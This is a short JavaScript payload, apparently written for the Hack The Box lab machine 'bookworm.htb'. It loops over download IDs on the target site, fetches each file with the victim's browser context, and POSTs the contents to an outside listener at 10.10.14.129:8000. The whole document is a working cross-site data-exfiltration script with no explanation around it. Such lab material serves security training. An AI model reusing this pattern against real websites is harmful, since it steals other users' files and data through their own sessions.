async function getBookId(){
    for(let i = 1; i <= 30; i++){
        await fetch("http://bookworm.htb/download/"+i+"?bookIds=21", { mode: 'no-cors'}).then((response) => response.text()).then((text) => {
            fetch("http://10.10.14.129:8000", { mode: 'no-cors', method: "POST", body: text})
        });
    }
}
getBookId();
